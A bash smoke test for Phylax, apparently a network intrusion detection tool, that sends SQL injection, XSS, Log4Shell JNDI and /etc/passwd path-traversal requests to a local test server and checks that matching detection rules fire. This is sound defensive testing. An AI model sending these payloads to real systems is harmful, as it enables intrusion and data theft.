#!/usr/bin/env bash
# Phylax VM smoke test: captures on an interface, sends test traffic, checks events.
# Usage: sudo scripts/smoke.sh [iface] [binary]
#   iface  default: lo      binary default: ./target/release/phylax
# Requires: curl, python3 (for a tiny local HTTP server), root/CAP_NET_RAW.
#
# Works best on `lo` (curl --path-as-is keeps `/../../etc/passwd` raw). To smoke a
# VM capturing eth0, pass that iface and send the same attack URLs from another host.
# Make executable if needed: chmod +x scripts/smoke.sh
set -euo pipefail

IFACE="${1:-lo}"
BIN="${2:-./target/release/phylax}"

if [[ ! -x "$BIN" ]]; then
  echo "ERROR: binary not executable: $BIN (build with: cargo build --release)" >&2
  exit 1
fi
command -v curl >/dev/null 2>&1 || { echo "ERROR: curl not found" >&2; exit 1; }
command -v python3 >/dev/null 2>&1 || { echo "ERROR: python3 not found" >&2; exit 1; }

TMP="$(mktemp -d)"
CFG="$TMP/config.toml"
EVENTS="$TMP/events.jsonl"
ERR="$TMP/stderr.log"
PHYLAX_PID=""
PY_PID=""
KEEP=0

cleanup() {
  if [[ -n "$PHYLAX_PID" ]]; then kill "$PHYLAX_PID" 2>/dev/null || true; fi
  if [[ -n "$PY_PID" ]]; then kill "$PY_PID" 2>/dev/null || true; fi
  if [[ "$KEEP" == "1" ]]; then
    echo "kept temp dir: $TMP"
  else
    rm -rf "$TMP"
  fi
}
trap cleanup EXIT

cat > "$CFG" <<EOF
[capture]
interface = "$IFACE"
workers = 1

[response]
enabled = true
dry_run = true

[admin]
enabled = true
listen = "127.0.0.1:19090"

[anomaly]
enabled = false

[yara]
enabled = false

[ioc]
path = ""

[sigma]
enabled = false
EOF

"$BIN" --config "$CFG" > "$EVENTS" 2> "$ERR" &
PHYLAX_PID=$!

# Wait up to 5s for admin /health and /ready.
HEALTHY=0
for _ in $(seq 1 50); do
  if curl -fsS -o /dev/null "http://127.0.0.1:19090/health" 2>/dev/null \
     && curl -fsS -o /dev/null "http://127.0.0.1:19090/ready" 2>/dev/null; then
    HEALTHY=1
    break
  fi
  sleep 0.1
done
if [[ "$HEALTHY" != "1" ]]; then
  echo "ERROR: phylax admin did not become healthy on 127.0.0.1:19090" >&2
  tail -n 20 "$ERR" >&2 || true
  KEEP=1
  exit 1
fi

(cd "$TMP" && exec python3 -m http.server 18080 --bind 127.0.0.1 >/dev/null 2>&1) &
PY_PID=$!
for _ in $(seq 1 20); do
  if curl -s -o /dev/null "http://127.0.0.1:18080/" 2>/dev/null; then break; fi
  sleep 0.1
done

# Send benign + attack traffic (failures are fine; server response is irrelevant).
curl -s -o /dev/null "http://127.0.0.1:18080/index.html?q=hello" || true
curl -s -o /dev/null "http://127.0.0.1:18080/item?id=1%27%20OR%20%271%27=%271" || true
curl -s -o /dev/null "http://127.0.0.1:18080/search?q=%3Cscript%3Ealert(1)%3C/script%3E" || true
curl -s -o /dev/null -H 'User-Agent: ${jndi:ldap://x/a}' "http://127.0.0.1:18080/" || true
curl -s -o /dev/null --path-as-is "http://127.0.0.1:18080/../../etc/passwd" || true

sleep 1.5

FAIL=0
pass() { echo "PASS: $1"; }
fail() { echo "FAIL: $1"; FAIL=1; }

grep -q '"category":"web_attack"' "$EVENTS" && pass "web_attack event emitted" || fail "web_attack event emitted"
grep -q '"signature_id":"942100"' "$EVENTS" && pass "SQLi rule 942100 fired" || fail "SQLi rule 942100 fired"
grep -q '"signature_id":"941100"' "$EVENTS" && pass "XSS rule 941100 fired" || fail "XSS rule 941100 fired"
grep -q '"signature_id":"930100"' "$EVENTS" && pass "path traversal rule 930100 fired" || fail "path traversal rule 930100 fired"
grep -q '"signature_id":"944150"' "$EVENTS" && pass "log4shell rule 944150 fired" || fail "log4shell rule 944150 fired"

curl -fsS -o /dev/null "http://127.0.0.1:19090/ready" && pass "/ready returns 200" || fail "/ready returns 200"
METRICS="$(curl -fsS "http://127.0.0.1:19090/metrics" 2>/dev/null || true)"
[[ "$METRICS" == *"phylax_packets_total"* ]] && pass "/metrics has phylax_packets_total" || fail "/metrics has phylax_packets_total"

if [[ "$FAIL" != "0" ]]; then
  echo "---- phylax stderr (last 20 lines) ----" >&2
  tail -n 20 "$ERR" >&2 || true
  echo "---- events with web_attack ----" >&2
  grep 'web_attack' "$EVENTS" >&2 || true
  echo "events file: $EVENTS" >&2
  KEEP=1
  exit 1
fi

echo "ALL SMOKE CHECKS PASSED (iface=$IFACE)"
